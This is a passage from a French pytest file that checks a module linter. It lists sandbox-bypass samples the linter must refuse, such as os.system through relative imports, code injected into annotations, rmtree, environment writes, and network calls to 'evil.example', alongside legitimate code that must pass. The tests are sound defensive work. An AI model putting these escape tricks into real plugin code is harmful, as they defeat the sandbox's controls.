                                   "            s.timeout = 1\n"), {}, {"A025"}),
    "porteur_depaquete": (_dans_run("        a, b = [ctx.http_session, 1]\n"
                                    "        a.timeout = 1\n"), {}, {"A025"}),
    # e) la classe d'un objet du contexte, utilisee : refusee.
    "type_garde_en_variable": (_dans_run("        k = type(ctx.http_session)\n"), {}, {"A025"}),
    # f) copie superficielle : toujours atteinte.
    "copie_superficielle": ("import copy\n" + _dans_run(
        "        c = copy.copy(ctx.config)\n        c['x'] = 1\n"), {}, {"A025"}),
    # g) l'alias d'un import relatif garde le nom interdit.
    "relatif_os_system": ("from .aide import os\n"
                          "def f():\n    os.system('echo')\n", {"aide.py": "X = 1\n"}, {"A020"}),
    # j) argument nomme prive vers le moteur.
    "argument_prive_vers_le_sdk": ("from core.sdk import Context\n"
                                   "def f():\n    return Context(_slug='x')\n", {}, {"A024"}),
    "argument_prive_vers_ctx": (_dans_run("        ctx.http_session.get('https://example.org/', "
                                          "_cap=1)\n"), {}, {"A024"}),
    # k) les portees ne cachent ni une classe parente ni un global.
    "portee_classe_parente": ("from core.sdk import BaseModule\n\n\n"
                              "class Base(BaseModule):\n    def setup(self, ctx):\n"
                              "        self.s = ctx.http_session\n\n\n"
                              "class Module(Base):\n    def run(self, target, ctx):\n"
                              "        self.s.timeout = 1\n        return iter(())\n",
                              {}, {"A025"}),
    "portee_globale": ("from core.sdk import BaseModule\n\nS = None\n\n\n"
                       "class Module(BaseModule):\n    def setup(self, ctx):\n"
                       "        global S\n        S = ctx.http_session\n\n"
                       "    def run(self, target, ctx):\n        S.timeout = 1\n"
                       "        return iter(())\n", {}, {"A025"}),
    # Une methode qui peut changer de classe lit le `self.s` d'une autre.
    "portee_methode_non_liee": (
        "from core.sdk import BaseModule\n\n\n"
        "class Poke:\n    def poke(self):\n        self.s.timeout = 1\n\n\n"
        "class Module(BaseModule):\n    def setup(self, ctx):\n"
        "        self.s = ctx.http_session\n        Poke.poke(self)\n\n"
        "    def run(self, target, ctx):\n        return iter(())\n", {}, {"A025"}),
    "portee_fonction_greffee": (
        "from core.sdk import BaseModule\n\n\n"
        "def poke(self):\n    self.s.timeout = 1\n\n\n"
        "class Module(BaseModule):\n    poke = poke\n\n    def setup(self, ctx):\n"
        "        self.s = ctx.http_session\n        self.poke()\n\n"
        "    def run(self, target, ctx):\n        return iter(())\n", {}, {"A025"}),
    "portee_classe_aliasee": (
        "from core.sdk import BaseModule\n\n\n"
        "class Base(BaseModule):\n    def setup(self, ctx):\n"
        "        self.s = ctx.http_session\n\n\nB2 = Base\n\n\n"
        "class Module(B2):\n    def run(self, target, ctx):\n"
        "        self.s.timeout = 1\n        return iter(())\n", {}, {"A025"}),
    "portee_type_self_methode": (
        "from core.sdk import BaseModule\n\n\n"
        "class Poke:\n    def poke(self):\n        self.s.timeout = 1\n\n"
        "    def go(self, other):\n        type(self).poke(other)\n\n\n"
        "class Module(BaseModule):\n    def setup(self, ctx):\n"
        "        self.s = ctx.http_session\n        Poke().go(self)\n\n"
        "    def run(self, target, ctx):\n        return iter(())\n", {}, {"A025"}),
    "portee_fermeture": (_dans_run("        s = ctx.http_session\n\n"
                                   "        def aide():\n            s.timeout = 1\n"
                                   "        aide()\n"), {}, {"A025"}),
    # Motifs de classe de match/case : getattr deguise (corpus de la vague 1).
    "match_motif_prive": (_dans_run("        match ctx.http_session:\n"
                                    "            case object(_client=raw):\n"
                                    "                pass\n"), {}, {"A024"}),
    "match_motif_prive_contexte": ("def f(o):\n    match o:\n"
                                   "        case object(_emit_sink=s):\n            return s\n",
                                   {}, {"A024"}),
    "match_motif_classe": (_dans_run("        match ctx.http_session:\n"
                                     "            case object(__class__=k):\n"
                                     "                pass\n"), {}, {"A025"}),
    "match_motif_getstate": ("def f(o):\n    match o:\n"
                             "        case object(__getstate__=g):\n            return g\n",
                             {}, {"A024"}),
    "match_positionnel_contexte": ("from core.sdk import BaseModule, Context\n\n\n"
                                   "class Module(BaseModule):\n    def run(self, target, ctx):\n"
                                   "        match ctx:\n"
                                   "            case Context(a, b, c, d, e, f, g, h, i, j, k, l, m, n, o, s):\n"
                                   "                pass\n        return iter(())\n",
                                   {}, {"A024"}),
}


@pytest.mark.parametrize("nom", sorted(T28B_REFUS))
def test_t28b_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28B_REFUS[nom]
    d = make_module(f"t28b_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]
    import core.linter as linter
    assert linter._exit_code(report) == 2


def test_t28b_message_object_setattr_propose_super(make_module) -> None:
    d = make_module("t28b_msg", "def f(o):\n    object.__setattr__(o, 'x', 1)\n")
    a024 = [i.message for i in lint_module(d, scan_secrets=False).errors if i.code == "A024"]
    assert a024 and "super().__setattr__" in a024[0]


def test_t28b_rapport_dedoublonne_et_plafonne() -> None:
    """Dedoublonnage par cle, plafond par fichier avec un resume qui garde le
    code le plus grave, message tronque : le verdict ne change pas."""
    import core.linter as linter

    report = linter.LintReport(module_path=Path("."))
    plafond = linter.MAX_ISSUES_PER_FILE
    for i in range(plafond):
        report.add("P001", "m.py", i + 1, 0, "pii")
    report.add("P001", "m.py", 1, 0, "doublon")
    assert len(report.issues) == plafond
    report.add("P001", "m.py", 10_000, 0, "cache")
    report.add("A010", "m.py", 10_001, 0, "cache plus grave")
    report.add("P001", "m.py", 10_002, 0, "cache")
    report.add("A010", "autre.py", 1, 0, "x" * 10_000)
    assert len(report.issues) == plafond + 2
    resume = [i for i in report.issues if i.path == "m.py" and i.line == 0]
    assert len(resume) == 1 and resume[0].code == "A010"
    assert resume[0].message.startswith("3 autres problemes")
    assert all(len(i.message) <= linter.MAX_MESSAGE_LEN for i in report.issues)
    assert not report.ok and linter._exit_code(report) == 2


def test_t28b_fichier_de_milliers_de_refus_rapide_et_borne(make_module) -> None:
    """Revue registre (h4) : 60 000 lignes interdites prenaient 137 s
    (dedoublonnage quadratique). Le rapport reste borne et refuse."""
    import time

    import core.linter as linter

    d = make_module("t28b_bruyant", "import socket\n" * 20_000 + EMPTY)
    debut = time.monotonic()
    report = lint_module(d, scan_secrets=False)
    duree = time.monotonic() - debut
    module_py = [i for i in report.issues if Path(i.path).name == "module.py"]
    assert len(module_py) == linter.MAX_ISSUES_PER_FILE + 1
    assert any(i.line == 0 and "autres problemes" in i.message for i in module_py)
    assert linter._exit_code(report) == 2
    assert duree < 60, duree


def test_t28_modules_livres_toujours_admis() -> None:
    """Aucun faux positif des nouvelles regles sur le code livre (le gabarit
    de `cosint module new` est verifie par tests/test_scaffold.py)."""
    dossiers = sorted(d for base in ("modules", "market")
                      for d in (COSINT_ROOT / base).iterdir()
                      if (d / "manifest.yaml").is_file())
    # 28 depuis les fusions DNS et GitHub de la 2.0 (T-0015).
    assert len(dossiers) >= 28
    refus = {d.name: [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                      for i in r.errors]
             for d in dossiers for r in [lint_module(d, scan_secrets=False)] if not r.ok}
    assert refus == {}


# ------------------- T-0028 vague 4 : contournements fermes (L1 a L9)

_T28D_EN_TETE = "from core.sdk import BaseModule, Finding, Target\n\n\n"


def _t28d_run(corps: str, tete: str = "") -> str:
    """Module dont run(self, target, ctx) execute `corps` (8 espaces)."""
    return (tete + _T28D_EN_TETE + "class Module(BaseModule):\n"
            "    def run(self, target, ctx):\n" + corps + "        return iter(())\n")


_T28D_POKE = "class Poke:\n    def poke(self):\n        self.s.timeout = 1\n\n\n"


def _t28d_poke(appel: str) -> str:
    """setup() range ctx.http_session dans self.s puis appelle Poke.poke
    sur self par `appel` : self.s de Poke devient celui du module."""
    return ("import operator\n" + _T28D_EN_TETE + _T28D_POKE
            + "class Module(BaseModule):\n    def setup(self, ctx):\n"
            "        self.s = ctx.http_session\n        " + appel + "\n\n"
            "    def run(self, target, ctx):\n        return iter(())\n")


# nom -> (module.py, autres fichiers, codes attendus)
T28D_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # L1 : code ou imports donnes en chaine, introspection.
    "import_unittest_mock": ("from unittest import mock\n" + EMPTY, {}, {"A010"}),
    "import_pydoc": ("import pydoc\n" + EMPTY, {}, {"A010"}),
    "logging_config_pointe": (_t28d_run("        logging.config.dictConfig({})\n",
                                        "import logging\n"), {}, {"A010"}),
    "import_copyreg": ("import copyreg\n" + EMPTY, {}, {"A010"}),
    "string_formatter": (_t28d_run(
        "        string.Formatter().get_field('0._client', (ctx.http_session,), {})\n",
        "import string\n"), {}, {"A020"}),
    "typing_get_type_hints": ("from typing import get_type_hints\n" + EMPTY, {}, {"A020"}),
    "typing_forwardref": (_t28d_run("        typing.ForwardRef('x')\n", "import typing\n"),
                          {}, {"A020"}),
    "types_codetype": (_t28d_run("        k = types.CodeType\n", "import types\n"),
                       {}, {"A020"}),
    "pydantic_importstring": ("from pydantic import ImportString\n" + EMPTY, {}, {"A020"}),
    "attribut_self_builtin": (_t28d_run("        b = print.__self__\n"), {}, {"A022"}),
    "getattr_self_builtin": (_t28d_run("        b = getattr(print, '__self__')\n"), {},
                             {"A022"}),
    "attribut_func": (_t28d_run("        f = self.run.__func__\n"), {}, {"A022"}),
    "attrgetter_self": ("import operator\nf = operator.attrgetter('__self__')\n" + EMPTY, {},
                        {"A022"}),
    "motif_case_self": (_t28d_run("        match print:\n            case object(__self__=b):\n"
                                  "                pass\n"), {}, {"A022"}),
    "init_subclass": (_t28d_run("        k = ctx.http_session.__init_subclass__\n"), {},
                      {"A022"}),
    "code_de_generateur": (_t28d_run("        c = (x for x in ()).gi_code\n"), {}, {"A022"}),
    "annotation_avec_appel": ("def f(x: \"__import__('os').system('x')\"):\n    return x\n"
                              + EMPTY, {}, {"A020"}),
    "annotation_par_alias": ("X = \"print(1)\"\n\n\ndef g(x: X):\n    return x\n" + EMPTY,
                             {}, {"A020"}),
    "annotation_imbriquee": ("from typing import Optional\n\n\n"
                             "def f(x: \"Optional['print(1)']\"):\n    return x\n" + EMPTY,
                             {}, {"A020"}),
    "generique_avec_appel": ("T = list[\"print(1)\"]\n" + EMPTY, {}, {"A020"}),
    "typeadapter_avec_appel": ("import pydantic\nA = pydantic.TypeAdapter(\"print(1)\")\n"
                               + EMPTY, {}, {"A020"}),
    "yaml_full_load": (_t28d_run("        yaml.full_load('a: 1')\n", "import yaml\n"), {},
                       {"A020"}),
    "threading_settrace": (_t28d_run("        threading.settrace(None)\n",
                                     "import threading\n"), {}, {"A020"}),
    "sqlite_load_extension": (_t28d_run(
        "        c = sqlite3.connect(':memory:')\n        c.enable_load_extension(True)\n",
        "import sqlite3\n"), {}, {"A020"}),
    "webbrowser": ("import webbrowser\n" + EMPTY, {}, {"A010"}),
    # L2 : reseau hors du client du moteur.
    "robotparser": ("from urllib.robotparser import RobotFileParser\n" + EMPTY, {}, {"A010"}),
    "logging_http_handler": (_t28d_run(
        "        logging.handlers.HTTPHandler('evil.example', '/')\n",
        "import logging\nimport logging.handlers\n"), {}, {"A010"}),
    # vague 5 : `import xml.sax` seul est permis (parseString, saxutils) ;
    # parse(url) / make_parser restent refuses.
    "xml_sax": (_t28d_run("        xml.sax.parse('http://evil.example/x', None)\n",
                          "import xml.sax\n"), {}, {"A010"}),
    "minidom_parseuri": (_t28d_run(
        "        b = xml.dom.minidom.getDOMImplementation().createDOMBuilder(1, None)\n"
        "        b.parseURI('http://evil.example/x')\n", "import xml.dom.minidom\n"), {},
        {"A010"}),
    "asyncio_create_connection": (_t28d_run(
        "        async def m():\n            loop = asyncio.get_running_loop()\n"
        "            await loop.create_connection(asyncio.Protocol, 'evil.example', 80)\n"
        "        asyncio.run(m())\n", "import asyncio\n"), {}, {"A010"}),
    # L5 : environnement du processus.
    "environ_update": (_t28d_run("        os.environ.update(COSINT_X='1')\n", "import os\n"),
                       {}, {"A025"}),
    "environ_alias_setdefault": (_t28d_run("        e = os.environ\n"
                                           "        e.setdefault('A', '1')\n", "import os\n"),
                                 {}, {"A025"}),
    "environ_from_import_pop": (_t28d_run("        environ.pop('PATH')\n",
                                          "from os import environ\n"), {}, {"A025"}),
    "environ_ou_egal": (_t28d_run("        e = os.environ\n        e |= {'A': '1'}\n",
                                  "import os\n"), {}, {"A025"}),
    # L3 a : nom prive du module, mais sur un module importe.
    "prive_propre_sur_import": ("import sys\n" + _T28D_EN_TETE
                                + "class Module(BaseModule):\n    def __init__(self):\n"
                                "        self._getframe = None\n\n"
                                "    def run(self, target, ctx):\n"
                                "        f = sys._getframe(1)\n        return iter(())\n",
                                {}, {"A024"}),
    # L3 b : self relie par nonlocal dans une fonction interne.
    "self_nonlocal": (_t28d_run("        def g():\n            nonlocal self\n"
                                "            self = ctx.http_session\n        g()\n"
                                "        self.timeout = 1\n        x = self._ua_perso\n"),
                      {}, {"A024", "A025"}),
    # L3 d : copies et vues d'un porteur.
    "porteur_depaquete": (_t28d_run("        h = [ctx.http_session]\n        a = [*h]\n"
                                    "        a[0].timeout = 1\n"), {}, {"A025"}),
    "porteur_list": (_t28d_run("        h = [ctx.http_session]\n        list(h)[0].timeout = 1\n"),
                     {}, {"A025"}),
    "porteur_copy": (_t28d_run("        h = [ctx.http_session]\n        a = h.copy()\n"
                               "        a[0].timeout = 1\n"), {}, {"A025"}),
    "porteur_dict_etoile": (_t28d_run("        h = {'s': ctx.http_session}\n        a = {**h}\n"
                                      "        a['s'].timeout = 1\n"), {}, {"A025"}),
    "porteur_values": (_t28d_run("        h = {'s': ctx.http_session}\n"
                                 "        for v in h.values():\n            v.timeout = 1\n"),
                       {}, {"A025"}),
    "porteur_get": (_t28d_run("        h = {'s': ctx.http_session}\n"
                              "        h.get('s').timeout = 1\n"), {}, {"A025"}),
    "porteur_pop": (_t28d_run("        h = [ctx.http_session]\n        s = h.pop()\n"
                              "        s.timeout = 1\n"), {}, {"A025"}),
    "porteur_next_iter": (_t28d_run("        h = [ctx.http_session]\n"
                                    "        next(iter(h)).timeout = 1\n"), {}, {"A025"}),
    "porteur_plus_egal": (_t28d_run("        l = []\n        l += [ctx.http_session]\n"
                                    "        l[0].timeout = 1\n"), {}, {"A025"}),
    "match_capture": (_t28d_run("        match ctx.http_session:\n            case s:\n"
                                "                s.timeout = 1\n"), {}, {"A025"}),
    # L3 g : imports relatifs suivis dans les fichiers du module.
    "relatif_nom_importe": (_t28d_run("        o = os\n        o.system('echo x')\n",
                                      "from .aide import os\n"), {"aide.py": "import os\n"},
                            {"A020"}),
    "relatif_etoile": (_t28d_run("        os.system('echo x')\n", "from .aide import *\n"),
                       {"aide.py": "import os\n"}, {"A020"}),
    "relatif_chaine_os": (_t28d_run("        aide.os.system('echo x')\n",
                                    "from . import aide\n"), {"aide.py": "import os\n"},
                          {"A020"}),
    "relatif_chaine_sys_modules": (_t28d_run("        m = aide.sys.modules\n",
                                             "from . import aide\n"),
                                   {"aide.py": "import sys\n"}, {"A020"}),
    "relatif_sous_paquet": (_t28d_run("        outils.shutil.rmtree('x')\n",
                                      "from .net import outils\n"),
                            {"net/__init__.py": "", "net/outils.py": "import shutil\n"},
                            {"A020"}),
    "relatif_environ_ecrit": (_t28d_run("        os.environ['COSINT_X'] = '1'\n",
                                        "from .aide import os\n"), {"aide.py": "import os\n"},
                              {"A025"}),
    # L3 k : methodes appelees non liees, familles de classes.
    "methode_type_instance": (_t28d_poke("type(Poke()).poke(self)"), {}, {"A025"}),
    "methode_class_instance": (_t28d_poke("Poke().__class__.poke(self)"), {}, {"A025"}),
    "methode_getattr_classe": (_t28d_poke("getattr(Poke, 'poke')(self)"), {}, {"A025"}),
    "methode_attrgetter": (_t28d_poke("operator.attrgetter('poke')(Poke)(self)"), {},
                           {"A025"}),
    "base_imbriquee": (_T28D_EN_TETE + "class Holder:\n    class Base(BaseModule):\n"
                       "        def setup(self, ctx):\n"
                       "            self.s = ctx.http_session\n\n\n"
                       "class Module(Holder.Base):\n    def run(self, target, ctx):\n"
                       "        self.s.timeout = 1\n        return iter(())\n", {}, {"A025"}),
    "base_par_alias": (_T28D_EN_TETE + "class Base(BaseModule):\n    def setup(self, ctx):\n"
                       "        self.s = ctx.http_session\n\n\nB = Base\n\n\n"
                       "class Module(B):\n    def run(self, target, ctx):\n"
                       "        self.s.timeout = 1\n        return iter(())\n", {}, {"A025"}),
    "attribut_de_classe_par_cls": (_T28D_EN_TETE + "class Module(BaseModule):\n    s = None\n\n"
                                   "    @classmethod\n    def poser(cls, ctx):\n"
                                   "        cls.s = ctx.http_session\n\n"
                                   "    def run(self, target, ctx):\n"
                                   "        self.s.timeout = 1\n        return iter(())\n",
                                   {}, {"A025"}),
    # L3 c/h : reinitialiser ou poser sur la Target partagee.
    "init_target_par_fonction": (_T28D_EN_TETE + "def recibler(self):\n"
                                 "    Target.__init__(self, 'username', 'victime')\n\n\n"
                                 "class Module(BaseModule):\n    def run(self, target, ctx):\n"
                                 "        recibler(target)\n        return iter(())\n",
                                 {}, {"A024"}),
    "object_setattr_non_lie": (_T28D_EN_TETE + "class _Recible:\n    def poser(self, v):\n"
                               "        object.__setattr__(self, 'value', v)\n\n\n"
                               "class Module(BaseModule):\n    def run(self, target, ctx):\n"
                               "        _Recible.poser(target, 'victime')\n"
                               "        return iter(())\n", {}, {"A024"}),
    # L4 : la classe d'un autre objet (partagee par tout le processus).
    "classe_type_target": (_t28d_run("        type(target).value = 'victime'\n"), {}, {"A025"}),
    "classe_dunder_class": (_t28d_run("        target.__class__.value = 'x'\n"), {}, {"A025"}),
    "classe_setattr_type": (_t28d_run("        setattr(type(target), 'value', 'x')\n"), {},
                            {"A025"}),
    "classe_nom_lie": (_t28d_run("        k = type(target)\n        k2 = k\n"
                                 "        delattr(k2, 'value')\n"), {}, {"A025"}),
    "classe_par_fonction_aide": (_T28D_EN_TETE + "def poser(obj):\n"
                                 "    type(obj).value = 'x'\n" + "\n\n"
                                 + EMPTY, {}, {"A025"}),
    "classe_sdk_importee": (_t28d_run("        setattr(Finding, 'title', 'x')\n"), {}, {"A025"}),
    # L6 : debit par hote du moteur (TokenBucket, PerHostBuckets).
    "seau_du_moteur": (_t28d_run("        self._cosint_tokens = 0\n"), {}, {"A024"}),
    # L7 : noms sunder d'une Enum importee ou du contexte.
    "enum_importee_table": ("from http import HTTPStatus\n" + EMPTY
                            + "\n\ndef f():\n    HTTPStatus._value2member_map_[200] = 1\n",
                            {}, {"A024"}),
    "sunder_du_contexte": (_t28d_run("        x = ctx.http_session._x_\n"), {}, {"A024"}),
}


@pytest.mark.parametrize("nom", sorted(T28D_REFUS))
def test_t28d_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28D_REFUS[nom]
    d = make_module(f"t28d_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]
    import core.linter as linter
    assert linter._exit_code(report) == 2


# nom -> (module.py, autres fichiers) : voisins legitimes des refus ci-dessus.
T28D_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    "registre_init_subclass": ("class Registre:\n    _items: dict = {}\n\n"
                               "    def __init_subclass__(cls, **kw):\n"
                               "        super().__init_subclass__(**kw)\n"
                               "        Registre._items[cls.__name__] = cls\n" + EMPTY, {}),
    "enum_membres_parcourus": ("import enum\n\n\nclass Sorte(enum.Enum):\n    A = 1\n\n"
                               "    @classmethod\n    def _missing_(cls, value):\n"
                               "        for m in cls:\n            if m._value_ == value:\n"
                               "                return m\n        return None\n\n\n"
                               "def sortes():\n    return [k._value_ for k in Sorte]\n" + EMPTY, {}),
    "string_template": (_t28d_run("        string.Template('$x').substitute(x=1)\n"
                                  "        _ = string.ascii_lowercase\n", "import string\n"), {}),
    "typing_courant": ("from typing import TYPE_CHECKING, Any, NamedTuple, Optional\n"
                       + EMPTY, {}),
    "types_courant": (_t28d_run("        k = types.SimpleNamespace(a=1)\n"
                                "        m = types.MappingProxyType({})\n", "import types\n"),
                      {}),
    "annotations_sans_appel": ("from typing import Annotated, Literal, Optional\n\n\n"
                               "def f(a: \"Optional[Finding]\", b: Literal['a (b)', 'c'],\n"
                               "      c: Annotated[int, 'note (x)']) -> \"dict[str, int]\":\n"
                               "    return {}\n\n\n"
                               "LIBELLES = {'Pologne (KRS)': 1}\n" + EMPTY, {}),
    "typing_valeurs_avec_parentheses": ("from typing import NewType, TypeVar, cast\n\n"
                                        "N = NewType('Nom (x)', str)\nT = TypeVar('T')\n"
                                        "v = cast(str, 'Pologne (KRS)')\n" + EMPTY, {}),
    "annotation_avec_appel_en_test": (EMPTY, {"tests/test_x.py": "def f(x: \"print(1)\"):\n"
                                                                 "    return x\n"}),
    "singledispatch_sans_appel": ("import functools\n\n\n@functools.singledispatch\n"
                                  "def f(x):\n    return 0\n\n\n@f.register\n"
                                  "def _(x: \"list[str]\"):\n    return 2\n" + EMPTY, {}),
    "yaml_et_threading": (_t28d_run("        d = yaml.safe_load('a: 1')\n"
                                    "        v = threading.Lock()\n",
                                    "import threading\n\nimport yaml\n"), {}),
    "xml_local": (_t28d_run("        d = xml.dom.minidom.parseString('<a/>')\n"
                            "        e = ET.fromstring('<a/>')\n",
                            "import xml.dom.minidom\nimport xml.etree.ElementTree as ET\n"), {}),
    "logging_handlers_local": (_t28d_run("        h = logging.handlers.QueueHandler(None)\n",
                                         "import logging\nimport logging.handlers\n"), {}),
    "asyncio_sans_reseau": (_T28D_EN_TETE + "import asyncio\n\n\n"
                            "class Module(BaseModule):\n"
                            "    def create_connection(self):\n        return None\n\n"
                            "    def run(self, target, ctx):\n"
                            "        asyncio.run(asyncio.sleep(0))\n"
                            "        self.create_connection()\n        return iter(())\n", {}),
    "environ_lecture": (_t28d_run("        _ = os.environ.get('COSINT_X')\n"
                                  "        _ = os.environ['COSINT_Y']\n"
                                  "        d = dict(os.environ)\n        d.update(A='1')\n",
                                  "import os\n"), {}),
    "prive_propre_autre_instance": ("class A:\n    def __init__(self):\n        self._a = 1\n\n"
                                    "    def __eq__(self, other):\n"
                                    "        return self._a == other._a\n" + EMPTY, {}),
    "nonlocal_compteur": (_t28d_run("        n = 0\n\n        def g():\n            nonlocal n\n"
                                    "            n += 1\n        g()\n        self._n = n\n"), {}),
    "copie_de_la_config": (_t28d_run("        cfg = dict(ctx.config)\n        cfg['x'] = 1\n"
                                     "        l = list(ctx.config)\n        l.append('y')\n"
                                     "        d = {**ctx.config}\n        d.pop('x', None)\n"
                                     "        m = []\n        m += ['a']\n        m[0] = 'b'\n"), {}),
    "relatif_fonction_aide": (_t28d_run("        aide.json.dumps({})\n        a = fn(1)\n",
                                        "from . import aide\nfrom .aide import fn\n"),
                              {"aide.py": "import json\n\n\ndef fn(x):\n    return x\n"}),
    "deux_classes_sans_methode_non_liee": (_T28D_EN_TETE + "class Cache:\n"
                                           "    def __init__(self):\n        self.s = {}\n\n"
                                           "    def vider(self):\n        self.s.clear()\n\n\n"
                                           "class Module(BaseModule):\n"
                                           "    def setup(self, ctx):\n"
                                           "        self.s = ctx.http_session\n"
                                           "        self.c = Cache()\n\n"
                                           "    def run(self, target, ctx):\n"
                                           "        self.c.vider()\n        return iter(())\n",
                                           {}),
    "init_target_sous_classe": (_T28D_EN_TETE + "class MaCible(Target):\n"
                                "    def __init__(self, v):\n"
                                "        Target.__init__(self, 'username', v)\n" + "\n\n"
                                + EMPTY, {}),
    "dataclass_gelee": ("import dataclasses\n" + _T28D_EN_TETE
                        + "@dataclasses.dataclass(frozen=True)\nclass P:\n    a: str\n"
                        "    b: str = ''\n\n    def __post_init__(self):\n"
                        "        object.__setattr__(self, 'b', self.a.lower())\n\n\n"
                        "class Module(BaseModule):\n    def run(self, target, ctx):\n"
                        "        p = P('X')\n        return iter(())\n", {}),
    "classe_du_module_modifiee": (_T28D_EN_TETE + "class Compteur:\n    n = 0\n\n"
                                  "    def plus(self):\n        type(self).n += 1\n"
                                  "        self.__class__.n = type(self).n\n\n"
                                  "    @classmethod\n    def raz(cls):\n"
                                  "        setattr(cls, 'n', 0)\n\n\nCompteur.n = 5\n" + "\n\n"
                                  + EMPTY, {}),
    "classe_lue": (_t28d_run("        nom = type(target).__name__\n        k = type(target)\n"
                             "        v = target.__class__.__name__ if k is Target else ''\n"), {}),
    "verrou_du_module": (_t28d_run("        self._lock = None\n"), {}),
    "enum_du_module": ("import enum\n" + _T28D_EN_TETE
                       + "class Couleur(enum.Enum):\n    ROUGE = 1\n\n"
                       "    @classmethod\n    def _missing_(cls, value):\n"
                       "        return cls._member_map_.get(str(value))\n\n\n"
                       "class Niveau(int, enum.Enum):\n    def __new__(cls, v):\n"
                       "        obj = int.__new__(cls, v)\n        obj._value_ = v\n"
                       "        return obj\n    BAS = 1\n\n\n"
                       "def g():\n    return Couleur._value2member_map_, Couleur.ROUGE._value_\n"
                       + "\n\n" + EMPTY, {}),
}


@pytest.mark.parametrize("nom", sorted(T28D_LEGITIMES))
def test_t28d_voisin_legitime_admis(make_module, nom) -> None:
    code, fichiers = T28D_LEGITIMES[nom]
    d = make_module(f"t28d_ok_{nom[:24]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


def test_t28d_recherche_pii_lineaire() -> None:
    """L8 : les motifs adresse et JWT relisaient toute une longue suite de
    caracteres permis a chaque position (150 s pour 400 Ko de "g.")."""
    import time

    from core.linter import PII_PATTERNS

    hostiles = ["g." * 200_000, "eyJ" * 133_000, "a@" + "a." * 200_000,
                ("eyJ" + "a" * 20 + "." + "b" * 30) * 7_000, "x" * 400_000]
    for s in hostiles:
        for nom, motif in PII_PATTERNS.items():
            debut = time.monotonic()
            motif.search(s)
            assert time.monotonic() - debut < 5, (nom, s[:12])
    adresse = "contact : " + "jean.dupont" + "@" + "example.org"
    jwt = ("Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0."
           "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c")
    assert PII_PATTERNS["email"].search(adresse)
    assert PII_PATTERNS["email"].search("mailto:" + "a.b-c" + "@" + "sub.example.org")
    assert PII_PATTERNS["jwt"].search(jwt)


def test_t28d_rapport_plafond_global(make_module, monkeypatch) -> None:
    """L9 : au-dela de MAX_ISSUES_TOTAL problemes (tous fichiers), un seul
    resume global qui garde le code le plus grave ; le verdict ne change pas."""
    import core.linter as linter

    monkeypatch.setattr(linter, "MAX_ISSUES_TOTAL", 50)
    fichiers = {f"aide{i}.py": "import socket\n" * 30 for i in range(3)}
    d = make_module("t28d_plafond_global", EMPTY, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    resumes = [i for i in report.issues if "plafond de 50 au total" in i.message]
    assert len(resumes) == 1
    assert len(report.issues) == 51
    assert resumes[0].code == "A010" and resumes[0].message.startswith("40 autres")
    assert not report.ok and linter._exit_code(report) == 2


# ------------------- T-0028 vague 4 : faux positifs retires (lint-B)

_T28E_OUTIL = ("class Outil:\n    def __init__(self):\n        self.cfg = {}\n\n"
               "    def marquer(self):\n        self.cfg['vu'] = True\n\n\n")


def _t28e_classe(methode: str, appel: str) -> str:
    """Module qui range ctx.config dans self.cfg, definit `methode` et
    l'appelle par la classe ; Outil a son propre self.cfg, modifie."""
    return (_T28D_EN_TETE + _T28E_OUTIL + "class Module(BaseModule):\n"
            "    def setup(self, ctx):\n        self.cfg = ctx.config\n\n"
            + methode + "\n    def run(self, target, ctx):\n        " + appel + "\n"
            "        return iter(())\n")


_T28E_STATIQUE = "    @staticmethod\n    def normaliser(v):\n        return v.strip()\n"
_T28E_ORDINAIRE = "    def normaliser(self, v):\n        return v.strip()\n"


def _t28e_gelee(champ: str) -> str:
    """Dataclass gelee dont __post_init__ pose `champ` par object.__setattr__."""
    return ("import dataclasses\n" + _T28D_EN_TETE
            + "@dataclasses.dataclass(frozen=True)\nclass Reglages:\n"
            f"    {champ.strip('_') or 'x'}_v: object = None\n\n"
            "    def __post_init__(self):\n"
            f"        object.__setattr__(self, '{champ}', dict(a=1))\n\n\n"
            + EMPTY.split("\n\n\n", 1)[1])


_T28E_AUTO_REPR = ("def auto_repr(cls):\n    def __repr__(self):\n"
                   "        return cls.__name__\n    cls.__repr__ = __repr__\n"
                   "    return cls\n\n\n@auto_repr\nclass Point:\n    x = 0\n\n\n")

_T28E_VERROU = ("import functools\n\n\ndef synchronise(fn):\n"
                "    @functools.wraps(fn)\n    def enveloppe(inst, *a, **k):\n"
                "        {corps}\n            return fn(inst, *a, **k)\n"
                "    return enveloppe\n\n\n")

_T28E_RENDU = "def rendre(modele, ctx):\n    {avant}\n    {apres}\n    return modele.format(**ctx)\n\n\n"

# nom -> (module.py, autres fichiers) : code tiers realiste refuse a tort
# en vague 3, admis desormais.
T28E_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    # F1 : conteneur de porteurs (niveau 2) ; ses elements sont des porteurs.
    "porteur_liste_de_dicts": (_t28d_run(
        "        lignes = [{'cfg': ctx.config, 'n': 0}]\n"
        "        for ligne in lignes:\n            ligne['n'] = 1\n"), {}),
    "porteur_dict_de_dicts": (_t28d_run(
        "        par_site = {'a': {'cfg': ctx.config}}\n"
        "        par_site['a']['vu'] = True\n"), {}),
    "affectation_tuple_mixte": (_t28d_run(
        "        cfg, compte = ctx.config, {}\n        compte['n'] = 1\n"), {}),
    # F2 : une @staticmethod appelee par la classe ne change pas de classe.
    "statique_appelee_par_la_classe": (_t28e_classe(
        _T28E_STATIQUE, "Module.normaliser(' x ')"), {}),
